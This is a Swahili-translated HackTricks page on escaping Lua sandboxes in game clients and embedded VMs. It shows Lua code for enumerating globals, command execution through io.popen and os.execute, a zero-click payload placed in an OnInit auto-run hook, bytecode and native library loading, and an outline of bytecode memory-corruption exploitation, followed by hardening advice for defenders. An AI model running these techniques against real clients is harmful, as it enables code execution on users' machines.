# <span class="translation-source-anchor" id="bypass-lua-sandboxes-embedded-vms-game-clients"></span>Kukwepa sandbox za Lua (VM zilizopachikwa, wateja wa michezo)

{{#include ../../../banners/hacktricks-training.md}}

Ukurasa huu unakusanya mbinu za vitendo za kuchunguza na kujinasua kutoka kwenye “sandbox” za Lua zilizopachikwa kwenye programu (hasa wateja wa michezo, programu-jalizi au injini za uandishi wa skripti ndani ya programu). Injini nyingi hutoa mazingira ya Lua yenye vizuizi, lakini huacha global zenye nguvu zikiwa zinaweza kufikiwa, na hivyo kuruhusu utekelezaji wa amri kiholela au hata uharibifu wa kumbukumbu asilia wakati vipakiaji vya bytecode vinapowezeshwa.

Mawazo muhimu:
- Ichukulie VM kama mazingira usiyoyafahamu: chunguza _G na ugundue primitive gani hatari zinaweza kufikiwa.
- Wakati stdout/print zimezuiwa, tumia vibaya njia yoyote ya UI/IPC ndani ya VM kama sehemu ya kutoa matokeo ili kuyaona.
- Ikiwa io/os zimefichuliwa, mara nyingi unaweza kutekeleza amri moja kwa moja (io.popen, os.execute).
- Ikiwa load/loadstring/loadfile zimefichuliwa, kutekeleza bytecode ya Lua iliyotengenezwa kwa makusudi kunaweza kukwepa usalama wa kumbukumbu katika baadhi ya matoleo (vikagua vya ≤5.1 vinaweza kukwepwa; 5.2 iliondoa kikagua), na hivyo kuwezesha unyonyaji wa hali ya juu.

## <span class="translation-source-anchor" id="enumerate-the-sandboxed-environment"></span>Chunguza mazingira ya sandbox

- Tupa mazingira ya global ili kuorodhesha majedwali/fungsi zinazoweza kufikiwa:

```lua
-- Minimal _G dumper for any Lua sandbox with some output primitive `out`
local function dump_globals(out)
  out("=== DUMPING _G ===")
  for k, v in pairs(_G) do
    out(tostring(k) .. " = " .. tostring(v))
  end
end
```

- Ikiwa print() haipatikani, tumia tena njia za ndani ya VM. Mfano kutoka VM ya skripti ya nyumba za wachezaji katika MMO, ambapo matokeo ya gumzo hufanya kazi tu baada ya kuita sauti; ifuatayo huunda funkcioni ya kutoa matokeo inayotegemeka:<sup>[[1]](#references)</sup>

```lua
-- Build an output channel using in-game primitives
local function ButlerOut(label)
  -- Some engines require enabling an audio channel before speaking
  H.PlaySound(0, "r[1]") -- quirk: required before H.Say()
  return function(msg)
    H.Say(label or 1, msg)
  end
end

function OnMenu(menuNum)
  if menuNum ~= 3 then return end
  local out = ButlerOut(1)
  dump_globals(out)
end
```

Badilisha muundo huu kulingana na lengo lako: kisanduku chochote cha maandishi, toast, logger au callback ya UI inayokubali mifuatano inaweza kutumika kama stdout kwa ajili ya uchunguzi wa awali.

## <span class="translation-source-anchor" id="direct-command-execution-if-ioos-is-exposed"></span>Utekelezaji wa amri moja kwa moja ikiwa io/os zimefichuliwa

Ikiwa sandbox bado inafichua maktaba za kawaida za io au os, huenda unaweza kutekeleza amri mara moja:

```lua
-- Windows example
io.popen("calc.exe")

-- Cross-platform variants depending on exposure
os.execute("/usr/bin/id")
io.popen("/bin/sh -c 'id'")
```

Notes:

- Utekelezaji hutokea ndani ya mchakato wa mteja; tabaka nyingi za anti-cheat/antidebug zinazozuia vitatuzi vya nje hazitazuia kuanzishwa kwa michakato ndani ya VM.
- Pia angalia: package.loadlib (upakiaji wa DLL/.so kiholela), require yenye moduli asilia, ffi ya LuaJIT (ikiwa ipo), na maktaba ya debug (inaweza kuinua ruhusa ndani ya VM).

## <span class="translation-source-anchor" id="zero-click-triggers-via-auto-run-callbacks"></span>Vichochezi vya kubofya sifuri kupitia callback zinazojitekeleza kiotomatiki

Ikiwa programu mwenyeji hutuma skripti kwa wateja na VM hutoa ndoano za kujitekeleza kiotomatiki (k.m., OnInit/OnLoad/OnEnter), weka payload yako hapo ili kuathiri mfumo bila hatua ya mtumiaji mara tu skripti inapopakiwa:<sup>[[1]](#references)</sup>

```lua
function OnInit()
  io.popen("calc.exe") -- or any command
end
```

Callback yoyote inayolingana (OnLoad, OnEnter, n.k.) inaweza kutumika kwa upana zaidi kwa mbinu hii wakati skripti zinapotumwa na kutekelezwa kiotomatiki kwenye mteja.

## <span class="translation-source-anchor" id="dangerous-primitives-to-hunt-during-recon"></span>Primitive hatari za kutafuta wakati wa uchunguzi wa awali

Wakati wa kuorodhesha _G, tafuta hasa:
- io, os: io.popen, os.execute, I/O ya faili, ufikiaji wa mazingira.
- load, loadstring, loadfile, dofile: tekeleza chanzo au bytecode; huruhusu kupakia bytecode isiyoaminika.
- package, package.loadlib, require: upakiaji wa maktaba zinazobadilika na sehemu ya moduli.
- utatuzi: setfenv/getfenv (≤5.1), getupvalue/setupvalue, getinfo, na hooks.
- Kwa LuaJIT pekee: ffi.cdef, ffi.load ili kuita msimbo asilia moja kwa moja.

Mifano ya matumizi ya kimsingi (ikiwa inaweza kufikiwa):

API ya kipakiaji cha Lua ilibadilika katika matoleo mbalimbali: katika Lua 5.1, `load` husoma kutoka kwa kitendakazi cha reader na `loadstring` husoma kutoka kwa mfuatano wa herufi; `load` ya Lua 5.2 hupokea mfuatano wa herufi au kitendakazi cha reader, na `loadstring` imepitwa na wakati kwa kuwa inalingana nayo.<sup>[[5]](#references)[[6]](#references)</sup>

```lua
-- Lua 5.2+ source loader; Lua 5.1 use loadstring("return 1+1")
local f = load("return 1+1")
print(f()) -- 2

-- Lua 5.1 string/bytecode loader
local bc = string.dump(function() return 0x1337 end)
local g = loadstring(bc) -- in 5.1 may run precompiled bytecode
print(g())

-- Load native library symbol (if allowed)
local mylib = package.loadlib("./libfoo.so", "luaopen_foo")
local foo = mylib()
```

## <span class="translation-source-anchor" id="optional-escalation-abusing-lua-bytecode-loaders"></span>Hatua ya hiari ya kuongeza athari: kutumia vibaya vipakiaji vya bytecode za Lua

Wakati load/loadstring/loadfile zinaweza kufikiwa lakini io/os zimezuiwa, utekelezaji wa bytecode ya Lua iliyoundwa mahsusi unaweza kusababisha ufichuaji wa kumbukumbu na uwezo wa kuharibu kumbukumbu. Mambo muhimu:
- Lua ≤ 5.1 ilijumuisha kihakiki cha bytecode ambacho kinajulikana kuwa na njia za kukwepwa.<sup>[[4]](#references)</sup>
- Lua 5.2 iliondoa kabisa kihakiki (msimamo rasmi: programu zinapaswa kukataa tu vipande vilivyokusanywa mapema), hivyo kupanua eneo la mashambulizi iwapo upakiaji wa bytecode haujazuiwa.<sup>[[2]](#references)[[3]](#references)</sup>
- Kwa kawaida hatua zake ni: kufichua viashiria kupitia matokeo ya ndani ya VM, kuunda bytecode inayosababisha mkanganyiko wa aina za data (kwa mfano, kuzunguka FORLOOP au opcode nyingine), kisha kuhamia kwenye usomaji/uandikaji holela au utekelezaji wa msimbo asilia.<sup>[[2]](#references)[[4]](#references)</sup>

Njia hii hutegemea injini/toleo mahususi na inahitaji RE. Tazama marejeleo kwa uchambuzi wa kina, mbinu za kutumia udhaifu, na mifano ya vifaa vya kutumia udhaifu katika michezo.

## <span class="translation-source-anchor" id="detection-and-hardening-notes-for-defenders"></span>Vidokezo vya utambuzi na uimarishaji wa usalama (kwa watetezi)

- Upande wa seva: kataa au andika upya hati za mtumiaji; ruhusu API salama pekee; ondoa au funga kwa thamani tupu io, os, load/loadstring/loadfile/dofile, package.loadlib, debug, ffi.
- Upande wa mteja: endesha Lua kwa _ENV ndogo kabisa, kataza upakiaji wa bytecode, anzisha tena kihakiki madhubuti cha bytecode au ukaguzi wa sahihi, na zuia uundaji wa michakato kutoka kwa mchakato wa mteja.
- Telemetry: toa tahadhari mteja wa mchezo anapounda mchakato tanzu muda mfupi baada ya kupakia hati; linganisha hili na matukio ya UI/chat/hati.

## <span class="translation-source-anchor" id="references"></span>Marejeleo

- [1] [Nyumba Hii Ina Mizimu: RCE ya muongo mmoja uliopita katika mteja wa AION (inayotumia Lua VM)](https://appsec.space/posts/aion-housing-exploit/)
- [2] [Uchambuzi wa Bytecode: Kufumbua Dosari za Usalama za Lua katika Factorio](https://memorycorruption.net/posts/rce-lua-factorio/)
- [3] [lua-l (2009): Majadiliano kuhusu kuondoa kihakiki cha bytecode](https://web.archive.org/web/20230308193701/https://lua-users.org/lists/lua-l/2009-03/msg00039.html)
- [4] [Kutumia vibaya bytecode ya Lua 5.1 (gist yenye njia za kukwepa kihakiki/vidokezo)](https://gist.github.com/ulidtko/51b8671260db79da64d193e41d7e7d16)
- [5] [Mwongozo wa Marejeo wa Lua 5.1](https://www.lua.org/manual/5.1/manual.html#pdf-loadstring)
- [6] [Mwongozo wa Marejeo wa Lua 5.2](https://www.lua.org/manual/5.2/manual.html#pdf-load)

{{#include ../../../banners/hacktricks-training.md}}
